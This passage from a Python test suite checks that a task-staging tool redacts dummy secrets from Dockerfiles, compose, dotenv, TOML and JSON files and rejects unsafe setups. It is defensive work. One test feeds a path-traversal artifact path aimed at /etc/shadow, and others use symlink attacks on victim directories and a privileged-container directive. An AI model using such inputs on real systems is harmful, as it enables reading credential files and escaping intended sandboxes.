            root=project,
        )


def test_qa_redacts_quoted_dashed_compose_env_keys_and_custom_inline_verifier_dockerfiles(
    tmp_path: Path,
) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    prod_dir = built.written[0]

    _ = (prod_dir / "environment" / "docker-compose.yaml").write_text(
        f"""services:
  sidecar:
    image: "{pinned_image}"
    environment:
      "QUOTED_DOUBLE_TOKEN": "nvfp4-double-secret-1234"
      'QUOTED_SINGLE_TOKEN': 'nvfp4-single-secret-5678'
      DASHED-KEY: "nvfp4-dashed-secret-9012"
      DOTTED.KEY: "nvfp4-dotted-secret-3456"
      NUMERIC_PIN: 987654
      BARE_KEY: "nvfp4-bare-secret-7890"
      PASS_KEY:
      KEEP_REF: "${{SIDE_TOKEN}}"
""",
        encoding="utf-8",
    )

    custom_dir = prod_dir / "tests" / "verifier"
    custom_dir.mkdir(parents=True)
    _ = (custom_dir / "Secretfile").write_text(
        f"""\ufeff# escape=`
FROM {pinned_image}
COPY .env /tmp/.env
ENV CUSTOM_DF_SECRET=`
nvfp4-custom-df-9999
ONBUILD ENV ONB_SECRET=nvfp4-onbuild-6666
""",
        encoding="utf-8",
    )
    subctx_dir = prod_dir / "tests" / "subctx"
    subctx_dir.mkdir(parents=True)
    _ = (subctx_dir / "Dockerfile").write_text(
        f"FROM {pinned_image}\nENV SUBCTX_SECRET=nvfp4-subctx-5555\n",
        encoding="utf-8",
    )
    sidecar_df_dir = prod_dir / "tests" / "sidecar" / "judge"
    sidecar_df_dir.mkdir(parents=True)
    _ = (sidecar_df_dir / "Dockerfile").write_text(
        f"FROM {pinned_image}\nCOPY .env /tmp/.env\nENV SIDECAR_SECRET=nvfp4-sidecar-4444\n",
        encoding="utf-8",
    )
    _ = (prod_dir / "tests" / "docker-compose.yaml").write_text(
        f"""services:
  custom_svc:
    build:
      context: .
      dockerfile: verifier/Secretfile
      args:
        MAP_ARG_SECRET: "nvfp4-map-arg-secret-1111"
  ctx_svc:
    build: subctx
  inline_svc:
    build:
      context: .
      args:
        - LIST_ARG_SECRET=nvfp4-list-arg-secret-2222
      dockerfile_inline: "FROM {pinned_image}\\nCOPY .envrc /tmp/.envrc\\nENV INLINE_DF_SECRET=nvfp4-inline-df-8888\\n"
""",
        encoding="utf-8",
    )
    _ = (prod_dir / "tests" / "docker-compose.yml").write_text(
        f'{{"services": {{"json_inline": {{"build": {{"context": ".", "dockerfile_inline": "FROM {pinned_image}\\nENV JSON_INLINE_SECRET=nvfp4-json-inline-7777\\n"}}}}}}}}\n',
        encoding="utf-8",
    )

    staged = tmp_path / "qa_clean"
    copy_task_tree_safe(prod_dir, staged)
    mirror = mirror_task_without_secrets(staged)
    env_compose_text = (mirror / "environment" / "docker-compose.yaml").read_text(
        encoding="utf-8"
    )
    assert "PASS_KEY: null" in env_compose_text
    assert 'KEEP_REF: "${SIDE_TOKEN}"' in env_compose_text
    assert "<redacted>" in env_compose_text

    secretfile_text = (mirror / "tests" / "verifier" / "Secretfile").read_text(
        encoding="utf-8"
    )
    assert "COPY .env" not in secretfile_text
    assert 'ENV CUSTOM_DF_SECRET="<redacted>"' in secretfile_text
    assert 'ONBUILD ENV ONB_SECRET="<redacted>"' in secretfile_text

    subctx_text = (mirror / "tests" / "subctx" / "Dockerfile").read_text(
        encoding="utf-8"
    )
    assert 'ENV SUBCTX_SECRET="<redacted>"' in subctx_text

    sidecar_df_text = (mirror / "tests" / "sidecar" / "judge" / "Dockerfile").read_text(
        encoding="utf-8"
    )
    assert "COPY .env" not in sidecar_df_text
    assert 'ENV SIDECAR_SECRET="<redacted>"' in sidecar_df_text
    assert "nvfp4-sidecar-4444" not in sidecar_df_text

    tests_yaml_text = (mirror / "tests" / "docker-compose.yaml").read_text(
        encoding="utf-8"
    )
    assert "COPY .envrc" not in tests_yaml_text
    assert "<redacted>" in tests_yaml_text

    tests_json_text = (mirror / "tests" / "docker-compose.yml").read_text(
        encoding="utf-8"
    )
    assert "<redacted>" in tests_json_text

    for secret in (
        "nvfp4-double-secret-1234",
        "nvfp4-single-secret-5678",
        "nvfp4-dashed-secret-9012",
        "nvfp4-dotted-secret-3456",
        "987654",
        "nvfp4-bare-secret-7890",
        "nvfp4-custom-df-9999",
        "nvfp4-onbuild-6666",
        "nvfp4-subctx-5555",
        "nvfp4-inline-df-8888",
        "nvfp4-json-inline-7777",
        "nvfp4-map-arg-secret-1111",
        "nvfp4-list-arg-secret-2222",
    ):
        for rel in (
            "environment/docker-compose.yaml",
            "tests/verifier/Secretfile",
            "tests/subctx/Dockerfile",
            "tests/docker-compose.yaml",
            "tests/docker-compose.yml",
        ):
            assert secret not in (mirror / rel).read_text(encoding="utf-8")

    orig_instruction = (prod_dir / "instruction.md").read_text(encoding="utf-8")
    for idx, leaked_secret in enumerate(
        (
            "nvfp4-double-secret-1234",
            "nvfp4-custom-df-9999",
            "nvfp4-inline-df-8888",
        )
    ):
        _ = (prod_dir / "instruction.md").write_text(
            f"{orig_instruction}\nleak {leaked_secret}\n", encoding="utf-8"
        )
        leak_dst = tmp_path / f"qa_leak_fail_{idx}"
        copy_task_tree_safe(prod_dir, leak_dst)
        with pytest.raises(ValueError, match="QA snapshot leaks setup secret"):
            _ = mirror_task_without_secrets(leak_dst)
    _ = (prod_dir / "instruction.md").write_text(orig_instruction, encoding="utf-8")

    _ = (prod_dir / "environment" / "docker-compose.yaml").write_text(
        f'{{"services": {{"sidecar": {{"image": "{pinned_image}", "environment": {{"S": "nvfp4-dup-secret-3333"}}, "environment": {{"S": "${{SAFE}}"}}}}}}}}\n',
        encoding="utf-8",
    )
    dup_dst = tmp_path / "qa_dup_json_fail"
    copy_task_tree_safe(prod_dir, dup_dst)
    with pytest.raises(ValueError, match="duplicate JSON key"):
        _ = mirror_task_without_secrets(dup_dst)

    _ = (prod_dir / "environment" / "docker-compose.yaml").write_text(
        f"""x-env: &anchor
  SECRET: "nvfp4-anchor-secret"
services:
  sidecar:
    image: "{pinned_image}"
    environment: *anchor
""",
        encoding="utf-8",
    )
    anchor_dst = tmp_path / "qa_anchor_fail"
    copy_task_tree_safe(prod_dir, anchor_dst)
    with pytest.raises(ValueError, match="unsupported YAML"):
        _ = mirror_task_without_secrets(anchor_dst)


def test_qa_redacts_dotenv_variants_verifier_env_preserves_0600_and_scans_linearly(
    tmp_path: Path,
) -> None:
    parsed = parse_dotenv(
        """export KEY_ONE = 'single-quoted-secret' # comment
KEY_TWO = bare-secret-val # trailing comment
KEY_THREE="double-quoted-secret"
"""
    )
    assert parsed == {
        "KEY_ONE": "single-quoted-secret",
        "KEY_TWO": "bare-secret-val",
        "KEY_THREE": "double-quoted-secret",
    }

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    prod_dir = built.written[0]

    upper_env = prod_dir / "environment" / "ria" / ".ENV"
    _ = upper_env.write_text(
        "TOKEN='first-secret-value'\nTOKEN='second-secret-value'\n",
        encoding="utf-8",
    )
    os.chmod(upper_env, 0o600)
    env_dir = prod_dir / "environment" / "ria" / ".env.d"
    env_dir.mkdir()
    _ = (env_dir / "secret.txt").write_text("dir-secret", encoding="utf-8")

    toml_path = prod_dir / "task.toml"
    _ = toml_path.write_text(
        toml_path.read_text(encoding="utf-8")
        + """
[verifier.env]
LITERAL_JUDGE_KEY = "super-secret-judge-literal"
KEEP_REF = "${JUDGE_TOKEN}"

[verifier.environment.env]
VE_SECRET = "verifier-env-literal-2222"

[[environment.mcp_servers]]
name = "srv"
[environment.mcp_servers.headers]
Authorization = "Bearer mcp-literal-3333"
""",
        encoding="utf-8",
    )
    _ = (prod_dir / "environment" / "docker-compose.yaml").write_text(
        f"""services:
  sidecar:
    image: "{pinned_image}"
    environment: # inline comment
    - LIST_SEC=compose-list-5555
    - KEEP_PASS
  flow_svc:
    image: "{pinned_image}"
    environment: {{ FLOW_SEC: "compose-flow-6666" }}
""",
        encoding="utf-8",
    )
    _ = (prod_dir / "environment" / "compose.yaml").write_text(
        f"""services:
  alt:
    image: "{pinned_image}"
    "environment":
      ALT_SEC: "compose-alt-7777"
  inline_q: {{ "image": "{pinned_image}", "environment": {{ "Q_SEC": "compose-quoted-7778" }} }}
""",
        encoding="utf-8",
    )
    _ = (prod_dir / "tests" / "docker-compose.yml").write_text(
        '{"services":{"v":{"environment":{"JSON_SEC":"compose-json-8888"}}}}\n',
        encoding="utf-8",
    )
    _ = (prod_dir / "tests" / "Dockerfile").write_text(
        f"""FROM {pinned_image}
ENV PATH="/opt/venv/bin:${{PATH}}"
ENV VERIFIER_DF_KEY=verifier-df-literal-0000
ENV VERIFIER_DF_SPACE verifier-df-space-0001
ENV MULTI_LINE=\\
  verifier-df-cont-8884
""",
        encoding="utf-8",
    )
    step_tests = prod_dir / "steps" / "s1" / "tests"
    step_tests.mkdir(parents=True)
    _ = (step_tests / "Dockerfile").write_text(
        f"FROM {pinned_image}\nENV STEP_SECRET=step-df-literal-9999\n",
        encoding="utf-8",
    )

    staged = tmp_path / "staged-qa"
    copy_task_tree_safe(prod_dir, staged)
    mirror = mirror_task_without_secrets(staged)
    assert not (mirror / "environment" / "ria" / ".ENV").exists()
    assert not (mirror / "environment" / "ria" / ".env.d").exists()
    assert (os.stat(staged / "environment" / "ria" / ".ENV").st_mode & 0o777) == 0o600

    mirror_toml = tomllib.loads((mirror / "task.toml").read_text(encoding="utf-8"))
    verifier_env = cast(dict[str, object], mirror_toml["verifier"]["env"])
    assert verifier_env["LITERAL_JUDGE_KEY"] == "<redacted>"
    assert verifier_env["KEEP_REF"] == "${JUDGE_TOKEN}"
    for leaked in (
        "super-secret-judge-literal",
        "verifier-env-literal-2222",
        "mcp-literal-3333",
        "compose-list-5555",
        "compose-flow-6666",
        "compose-alt-7777",
        "compose-quoted-7778",
        "compose-json-8888",
        "verifier-df-literal-0000",
        "verifier-df-space-0001",
        "verifier-df-cont-8884",
        "step-df-literal-9999",
    ):
        for rel_file in (
            "task.toml",
            "environment/docker-compose.yaml",
            "environment/compose.yaml",
            "tests/docker-compose.yml",
            "tests/Dockerfile",
            "steps/s1/tests/Dockerfile",
        ):
            assert leaked not in (mirror / rel_file).read_text(encoding="utf-8")

    victim_parent = tmp_path / "victim_parent"
    (victim_parent / "staged").mkdir(parents=True)
    precious = victim_parent / "staged" / "precious.txt"
    _ = precious.write_text("keep-me", encoding="utf-8")
    link_parent = tmp_path / "link_parent"
    os.symlink(victim_parent, link_parent)
    with pytest.raises(ValueError, match="symlink"):
        _ = stage_qa_task(prod_dir, link_parent / "staged")
    assert precious.read_text(encoding="utf-8") == "keep-me"

    victim_dir = tmp_path / "victim_dir"
    victim_dir.mkdir()
    pre_dst = tmp_path / "pre_dst"
    pre_dst.mkdir()
    os.symlink(victim_dir, pre_dst / "environment")
    with pytest.raises(ValueError, match="symlink refused"):
        copy_task_tree_safe(prod_dir, pre_dst)
    assert list(victim_dir.iterdir()) == []

    _ = (prod_dir / "environment" / "ria" / "src" / "sdpa" / "leak.py").write_text(
        'val = "first-secret-value"\n', encoding="utf-8"
    )
    leak_stage = tmp_path / "staged-qa-leak"
    copy_task_tree_safe(prod_dir, leak_stage)
    with pytest.raises(ValueError, match="QA snapshot leaks setup secret 'TOKEN'"):
        _ = mirror_task_without_secrets(leak_stage)

    perf_src = tmp_path / "perf_src"
    perf_snap = tmp_path / "perf_snap"
    (perf_src / "environment" / "ria").mkdir(parents=True)
    perf_snap.mkdir()
    _ = (perf_src / "environment" / "ria" / ".env").write_text(
        "\n".join(f"K{idx}=secret_needle_{idx:05d}" for idx in range(2000)) + "\n",
        encoding="utf-8",
    )
    _ = (perf_snap / "blob.bin").write_bytes(b"a" * (1024 * 1024))
    start = time.monotonic()
    verify_no_setup_secrets_leaked(perf_src, perf_snap)
    max_perf_scan_sec = 5.0
    assert (time.monotonic() - start) < max_perf_scan_sec

    bloated_src = tmp_path / "bloated_src"
    bloated_src.mkdir()
    chunk_line = "K=" + ("x" * 100) + "\n"
    chunk_text = chunk_line * 2000
    for idx in range(6):
        _ = (bloated_src / f".env.{idx}").write_text(chunk_text, encoding="utf-8")
    with pytest.raises(ValueError, match="total byte cap|max_bytes"):
        verify_no_setup_secrets_leaked(bloated_src, perf_snap)

    wide_needles = [(f"K{idx}", f"u{idx:06d}_" + ("a" * 30)) for idx in range(7000)]
    with pytest.raises(ValueError, match="automaton node cap|secret scan exceeds cap"):
        verify_no_setup_secrets_leaked(
            tmp_path / "empty_src" if (tmp_path / "empty_src").exists() else perf_snap,
            perf_snap,
            extra_secrets=wide_needles,
        )


def test_qa_redacts_config_json_overrides_toml_numbers_and_encoded_needles(
    tmp_path: Path,
) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        overrides=[
            "verifier.env="
            + json.dumps(
                {
                    "PLAIN_KEY": "plain-ascii-secret-2020",
                    "ESC_KEY": 'dummy"secret\\1234',
                    "MULTI_KEY": "dummy-line1\ndummy-line2-2020",
                    "UNI_KEY": "dummy_caf\u00e9_2020",
                }
            ),
            "verifier.container.env=" + json.dumps({"DUMMY_CENV": "dummy\tcenv-2020"}),
            "verifier.sidecars="
            + json.dumps(
                {
                    "judge": {
                        "image": {"base": pinned_image},
                        "env": {"DB_PASS": 'db"pass\\2020'},
                    }
                }
            ),
        ],
        lint=False,
    )
    prod_dir = built.written[0]
    toml_path = prod_dir / "task.toml"
    _ = toml_path.write_text(
        toml_path.read_text(encoding="utf-8")
        + """
[metadata.env]
PIN = 987654
RATE = 1234.56
""",
        encoding="utf-8",
    )

    qa_dir = stage_qa_task(prod_dir, tmp_path / "qa_ok")
    mirror = qa_dir / "environment" / "task"
    for cfg_path in (
        mirror / "environment" / "ria" / f"{prod_dir.name}.json",
        mirror / "tests" / "ria" / f"{prod_dir.name}.json",
    ):
        cfg_text = cfg_path.read_text(encoding="utf-8")
        for leaked in (
            "plain-ascii-secret-2020",
            'dummy\\"secret\\\\1234',
            "dummy-line2-2020",
            "dummy_caf",
            "cenv-2020",
            "pass",
        ):
            assert leaked not in cfg_text, (cfg_path, leaked)
    mirror_toml = (mirror / "task.toml").read_text(encoding="utf-8")
    assert "987654" not in mirror_toml
    assert "1234.56" not in mirror_toml

    instr_path = prod_dir / "instruction.md"
    orig_instr = instr_path.read_text(encoding="utf-8")
    uni_secret = "dummy_caf\u00e9_2020"
    raw_bytes = uni_secret.encode("utf-8")
    encoded_variants = [
        json.dumps("dummy-line1\ndummy-line2-2020", ensure_ascii=True)[1:-1],
        json.dumps(uni_secret, ensure_ascii=True)[1:-1],
        base64.b64encode(raw_bytes).decode("ascii"),
        base64.urlsafe_b64encode(raw_bytes).decode("ascii").rstrip("="),
        raw_bytes.hex(),
        raw_bytes.hex().upper(),
        urllib.parse.quote(uni_secret, safe=""),
    ]
    for encoded in encoded_variants:
        _ = instr_path.write_text(f"{orig_instr}\n{encoded}\n", encoding="utf-8")
        with pytest.raises(ValueError, match="QA snapshot leaks setup secret"):
            _ = stage_qa_task(prod_dir, tmp_path / "qa_encoded_leak")


def test_qa_redaction_service_named_build_json_escapes_compose_dollars_and_multistage(
    tmp_path: Path,
) -> None:
    from ria.qa import redact_compose_ast_node, redact_config_overrides_dict

    compose_doc: dict[str, object] = {
        "services": {
            "build": {
                "image": pinned_image,
                "environment": {"KEY": "s$$ecret_build_svc_9999"},
                "command": [
                    "srv",
                    "--api-key",
                    "cmd$$secret_8888",
                    "--token=eq$$secret_7777",
                    "Bearer br$$secret_6666",
                ],
            }
        }
    }
    redacted_c: list[tuple[str, str]] = []
    custom_dfs: list[tuple[Path, str, str, bool]] = []
    assert redact_compose_ast_node(
        compose_doc,
        stage_dir=tmp_path,
        rel_label="tests/docker-compose.yaml",
        redacted=redacted_c,
        custom_dockerfiles=custom_dfs,
    )
    vals_c = {val for _, val in redacted_c}
    assert "s$ecret_build_svc_9999" in vals_c
    assert "cmd$secret_8888" in vals_c
    assert "eq$secret_7777" in vals_c
    assert "br$secret_6666" in vals_c

    overrides_map: dict[str, object] = {
        "foo.command": {"env": {"HIDDEN_OVERRIDE": "override_secret_5555"}}
    }
    redacted_o: list[tuple[str, str]] = []
    assert redact_config_overrides_dict(
        overrides_map,
        rel_label="tests/ria/x.json",
        redacted=redacted_o,
    )
    assert any(v == "override_secret_5555" for _, v in redacted_o)

    modern_df = f"""FROM {pinned_image}
ENV MULTILINE="line1\\ncaf\\u00e9-secret-9999" TABBED="prefix\\tdummy-tab-secret-9999"
ARG PEM="a\\"b\\ncaf\\u00e9-arg-9999\\$tail"
"""
    redacted_df: list[tuple[str, str]] = []
    _, df_changed = sanitize_dockerfile_text(
        modern_df,
        rel_label="tests/Dockerfile",
        strip_dotenv_copy=True,
        redact_env=True,
        redacted=redacted_df,
    )
    assert df_changed is True
    vals_df = {val for _, val in redacted_df}
    assert "line1\ncafé-secret-9999" in vals_df
    assert "prefix\tdummy-tab-secret-9999" in vals_df
    assert 'a"b\ncafé-arg-9999$tail' in vals_df

    multi_agent_df = f"""FROM {pinned_image} AS builder
ARG HF_TOKEN="hf_stage1_secret_1111"
ENV BUILD_KEY="stage1_env_secret_2222"
FROM {pinned_image}
ARG FINAL_ARG="final_arg_secret_3333"
ONBUILD ENV ONB_KEY="onbuild_secret_4444"
ENV PATH="/opt/ria/bin:${{PATH}}"
ENV AGY_CLI_DISABLE_AUTO_UPDATE="true"
"""
    redacted_multi: list[tuple[str, str]] = []
    out_multi, multi_changed = sanitize_dockerfile_text(
        multi_agent_df,
        rel_label="environment/Dockerfile",
        strip_dotenv_copy=True,
        redact_env=False,
        redacted=redacted_multi,
    )
    assert multi_changed is True
    for leaked in (
        "hf_stage1_secret_1111",
        "stage1_env_secret_2222",
        "final_arg_secret_3333",
        "onbuild_secret_4444",
    ):
        assert leaked not in out_multi
        assert any(v == leaked for _, v in redacted_multi)
    assert 'ENV PATH="/opt/ria/bin:${PATH}"' in out_multi
    assert 'ENV AGY_CLI_DISABLE_AUTO_UPDATE="true"' in out_multi


def test_qa_linear_regexes_ram_caps_fail_closed_staging_and_spaceeq_dotenv(
    tmp_path: Path,
) -> None:
    from ria.fs import parse_dotenv_entries
    from ria.qa import (
        extract_shell_fallback_values,
        is_secret_cmd_flag,
        redact_mirror_config_json_secrets,
    )

    t0 = time.monotonic()
    assert is_secret_cmd_flag("--" + "key" * 8000 + "!") is False
    assert is_secret_cmd_flag("--api-key") is True
    assert extract_shell_fallback_values("${a=" * 8000) == []
    assert extract_shell_fallback_values("${a=" * 8000 + "}") == ["${a=" * 7999]
    assert extract_shell_fallback_values("${FOO:-sec_1234} ${BAR=sec_5678}") == [
        "sec_1234",
        "sec_5678",
    ]
    assert (time.monotonic() - t0) < 0.5

    spaceeq = parse_dotenv_entries(
        "EMPTY2= K9=dummy-spaceeq2-secret-9999\nEMPTY3= export K10=dummy-spaceeq3-secret-8888\n",
        include_shell_splits=True,
    )
    spaceeq_vals = {val for _, val in spaceeq}
    assert "dummy-spaceeq2-secret-9999" in spaceeq_vals
    assert "dummy-spaceeq3-secret-8888" in spaceeq_vals

    deep_snap = tmp_path / "deep_snap"
    (deep_snap / "environment" / "ria").mkdir(parents=True)
    deep_json = '{"a":' * 40 + "1" + "}" * 40
    _ = (deep_snap / "environment" / "ria" / "deep.json").write_text(
        deep_json, encoding="utf-8"
    )
    with pytest.raises(ValueError, match="nesting cap"):
        _ = redact_mirror_config_json_secrets(deep_snap)

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    good_task = built.written[0]

    bad_missing_inst = tmp_path / "bad_missing_inst"
    _ = shutil.copytree(good_task, bad_missing_inst)
    (bad_missing_inst / "instruction.md").unlink()
    with pytest.raises(ValueError, match="QA staging requires a strict ria task"):
        _ = stage_qa_task(bad_missing_inst, tmp_path / "out_missing_inst")
    with pytest.raises(ValueError, match="QA staging requires a strict ria task"):
        _ = run_task(
            bad_missing_inst,
            agent="oracle",
            qa=True,
            dry_run=True,
        )

    bad_priv = tmp_path / "bad_priv"
    _ = shutil.copytree(good_task, bad_priv)
    _ = (bad_priv / "environment" / "docker-compose.yaml").write_text(
        f'services:\n  svc:\n    image: "{pinned_image}"\n    privileged: true\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="disallowed Compose directive"):
        _ = stage_qa_task(bad_priv, tmp_path / "out_priv")

    bad_traversal = tmp_path / "bad_traversal"
    _ = shutil.copytree(good_task, bad_traversal)
    toml_p = bad_traversal / "task.toml"
    _ = toml_p.write_text(
        toml_p.read_text(encoding="utf-8")
        + '\nartifacts = ["/home/agent/qa/../../etc/shadow"]\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="strict ria task|artifact"):
        _ = stage_qa_task(bad_traversal, tmp_path / "out_trav")

    bad_root_agent = tmp_path / "bad_root_agent"
    _ = shutil.copytree(good_task, bad_root_agent)
    rt_toml = bad_root_agent / "task.toml"
    _ = rt_toml.write_text(
        rt_toml.read_text(encoding="utf-8").replace(
            'user = "agent"',
            'user = "root"',
            1,
        ),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="QA staging requires a strict ria task"):
        _ = stage_qa_task(bad_root_agent, tmp_path / "out_root_agent")


def test_qa_dotenv_encodings_toml_compose_custody_and_heredoc_regressions(
    tmp_path: Path,
) -> None:
    import base64
    import datetime

    from ria.fs import parse_dotenv_entries
    from ria.qa import (
        expand_secret_needles,
        is_dotenv_copy_line,
        sanitize_dockerfile_text,
        stage_qa_task_in_tempdir,
        verify_no_setup_secrets_leaked,
    )

    entries = dict(
        parse_dotenv_entries(
            """export K1=$'sk-ansic-secret-9999'
K2=$'sk-bare-ansic-secret-9999'
export K3=$"sk-locale-secret-9999"
if [ -n "$X" ]; then export K4="sk-inline-if-9999"; fi
[ -f x ] && export K5="sk-and-9999"
{ export K6="sk-brace-9999"; }
(export K7="sk-paren-9999")
PAD="zxqv_pad_only"\rHF_TOKEN="sk-lone-cr-secret-9999"\rCONT=\\
  sk-indented-cont-9999
"""
        )
    )
    assert entries["K1"] == "sk-ansic-secret-9999"
    assert entries["K2"] == "sk-bare-ansic-secret-9999"
    assert entries["K3"] == "sk-locale-secret-9999"
    assert entries["K4"] == "sk-inline-if-9999"
    assert entries["K5"] == "sk-and-9999"
    assert entries["K6"] == "sk-brace-9999"
    assert entries["K7"] == "sk-paren-9999"
    assert entries["HF_TOKEN"] == "sk-lone-cr-secret-9999"
    assert entries["CONT"] == "sk-indented-cont-9999"

    secret = "hf_super_secret_9999"
    needles = set(expand_secret_needles(secret))
    shift1_b64 = base64.b64encode(b"a" + secret.encode("utf-8"))
    shift2_b64 = base64.b64encode(b'{"token": "' + secret.encode("utf-8") + b'"}')
    assert any(pat in shift1_b64 for pat in needles)
    assert any(pat in shift2_b64 for pat in needles)
    assert secret.encode("utf-16-le") in needles
    assert secret.encode("utf-16-be") in needles
    assert b"sk-partially-quoted-9999" in set(
        expand_secret_needles('Bearer "sk-partially-quoted-9999"')
    )
    assert b"sk-fallback-toml-9999" in set(
        expand_secret_needles("${JUDGE_KEY:-sk-fallback-toml-9999}")
    )

    big_json = json.dumps({f"k{i}": f"val-{i:04d}-token" for i in range(600)})
    min_big_json_bytes = 15_000
    assert len(big_json) > min_big_json_bytes
    big_needles = expand_secret_needles(big_json)
    assert b"val-0001-token" in big_needles

    toml_with_emoji_and_dt = dump_toml(
        {
            "metadata": {
                "description": "fast kernel \U0001f680",
                "created_at": datetime.datetime(
                    2026,
                    12,
                    15,
                    10,
                    0,
                    0,
                    tzinfo=datetime.UTC,
                ),
            }
        }
    )
    assert "\\ud83d" not in toml_with_emoji_and_dt
    parsed_toml = tomllib.loads(toml_with_emoji_and_dt)
    assert parsed_toml["metadata"]["description"] == "fast kernel \U0001f680"

    assert is_dotenv_copy_line('COPY [".env","/ria_cfg"]')
    assert is_dotenv_copy_line("COPY .env.d/token /ria/.env.d/token")
    assert is_dotenv_copy_line("COPY <<EOF /ria/.env.d/inline_token")

    hd_redacted: list[tuple[str, str]] = []
    sanitized_hd, changed_hd = sanitize_dockerfile_text(
        f"FROM {pinned_image}\nCOPY <<EOF /ria/.env\nHEREDOC_KEY=sk-heredoc-unrecorded-9999\nEOF\n",
        rel_label="tests/Dockerfile",
        strip_dotenv_copy=True,
        redact_env=True,
        redacted=hd_redacted,
    )
    assert changed_hd is True
    assert "sk-heredoc-unrecorded-9999" not in sanitized_hd
    assert any(v == "sk-heredoc-unrecorded-9999" for _, v in hd_redacted)

    legacy_redacted: list[tuple[str, str]] = []
    _, _ = sanitize_dockerfile_text(
        f"FROM {pinned_image}\nENV JUDGE_KEY sk-legacy\\ escaped\\ 9999\n",
        rel_label="tests/Dockerfile",
        strip_dotenv_copy=True,
        redact_env=True,
        redacted=legacy_redacted,
    )
    assert any(v == "sk-legacy escaped 9999" for _, v in legacy_redacted)

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    base_task = built.written[0]

    envd_task = tmp_path / "envd_task"
    _ = shutil.copytree(base_task, envd_task)
    envd_dir = envd_task / "environment" / ".env.d"
    envd_dir.mkdir(parents=True)
    _ = (envd_dir / "tokens").write_text(
        "v=1\nsk-envd-raw-secret-9999\n", encoding="utf-8"
    )
    _ = (envd_task / "instruction.md").write_text(
        "leak sk-envd-raw-secret-9999\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = stage_qa_task(envd_task, tmp_path / "qa_envd_outer")
    shutil.rmtree(envd_dir)
    ria_envd_dir = envd_task / "environment" / "ria" / ".env.d"
    ria_envd_dir.mkdir(parents=True)
    _ = (ria_envd_dir / "tokens").write_text(
        "v=1\nsk-envd-raw-secret-9999\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="unexpected dotenv file"):
        _ = stage_qa_task(envd_task, tmp_path / "qa_envd_out")
    envd_mirror_stage = tmp_path / "qa_envd_mirror"
    copy_task_tree_safe(envd_task, envd_mirror_stage)
    with pytest.raises(ValueError, match="leaks setup secret"):
        _ = mirror_task_without_secrets(envd_mirror_stage)

    nested_task = tmp_path / "nested_task"
    _ = shutil.copytree(base_task, nested_task)
    nested_toml = nested_task / "task.toml"
    nested_toml_extra = """
# OLD_KEY = "sk-comment-secret-9999"
[metadata.ENV]
API_KEY = "sk-upper-env-9999"
[metadata.Headers]
Authorization = "Bearer sk-upper-hdr-9999"
[metadata.env.nested]
API_KEY = "sk-nested-toml-9999"
"""
    orig_nested = nested_toml.read_text(encoding="utf-8")
    _ = nested_toml.write_text(
        orig_nested.replace(
            'artifacts = ["/home/agent/kernel.py"]',
            'artifacts = ["/home/agent/qa/report.txt"]',
            1,
        )
        + nested_toml_extra,
        encoding="utf-8",
    )
    _ = (nested_task / "environment" / "ria" / "extra.json").write_text(
        json.dumps(
            {
                "env": {"JUDGE_KEY": "sk-non-override-json-9999"},
                "overrides": {
                    "verifier": {
                        "kind": "env",
                        "args": ["PATH", "/usr/bin"],
                        "env": {"SMUGGLED_KEY": "sk-json-early-ret-9999"},
                    },
                    "verifier.sidecars.judge.command": [
                        "vllm",
                        "serve",
                        "--api-key",
                        "sk-override-cmd-9999",
                    ],
                },
            }
        ),
        encoding="utf-8",
    )
    qa_nested = stage_qa_task(nested_task, tmp_path / "qa_nested_out")
    mirror_toml_text = (qa_nested / "environment" / "task" / "task.toml").read_text(
        encoding="utf-8"
    )
    for leaked in (
        "sk-comment-secret-9999",
        "sk-upper-env-9999",
        "sk-upper-hdr-9999",
        "sk-nested-toml-9999",
    ):
        assert leaked not in mirror_toml_text
    mirror_json_text = (
        qa_nested / "environment" / "task" / "environment" / "ria" / "extra.json"
    ).read_text(encoding="utf-8")
    for leaked in (
        "sk-non-override-json-9999",
        "sk-json-early-ret-9999",
        "sk-override-cmd-9999",
    ):
        assert leaked not in mirror_json_text
    qa_parsed = tomllib.loads((qa_nested / "task.toml").read_text(encoding="utf-8"))
    assert "/home/agent/qa/report.txt" not in qa_parsed["artifacts"]
    assert "/home/agent/qa" in qa_parsed["artifacts"]

    compose_task = tmp_path / "compose_task"
    _ = shutil.copytree(base_task, compose_task)
    _ = (compose_task / "environment" / "docker-compose.yaml").write_text(
        f'services:\n  judge:\n    image: "{pinned_image}"\n    env_file: ./judge.vars\n',
        encoding="utf-8",
    )
    with pytest.raises(
        ValueError, match="disallowed Compose directive|forbidden Compose directive"
    ):
        _ = stage_qa_task(compose_task, tmp_path / "qa_compose_bad")

    victim_parent = tmp_path / "victim_parent"
    (victim_parent / "nvfp4").mkdir(parents=True)
    _ = (victim_parent / "nvfp4" / "keep.txt").write_text(
        "precious\n", encoding="utf-8"
    )
    sym_tmp = tmp_path / "sym_tmp"
    os.symlink(victim_parent, sym_tmp)
    with pytest.raises(ValueError, match="symlink refused"):
        _ = stage_qa_task_in_tempdir(
            base_task,
            "nvfp4",
            str(sym_tmp),
        )
    assert (victim_parent / "nvfp4" / "keep.txt").read_text(
        encoding="utf-8"
    ) == "precious\n"

    precious_file = tmp_path / "precious_script.py"
    _ = precious_file.write_text("print('keep')\n", encoding="utf-8")
    with pytest.raises(ValueError, match="must be a directory"):
        _ = stage_qa_task(base_task, precious_file)
    assert precious_file.read_text(encoding="utf-8") == "print('keep')\n"

    preexist_task = tmp_path / "preexist_task"
    _ = shutil.copytree(base_task, preexist_task)
    _ = (preexist_task / "environment" / "task").write_text("file", encoding="utf-8")
    with pytest.raises(ValueError, match="pre-existing environment/task"):
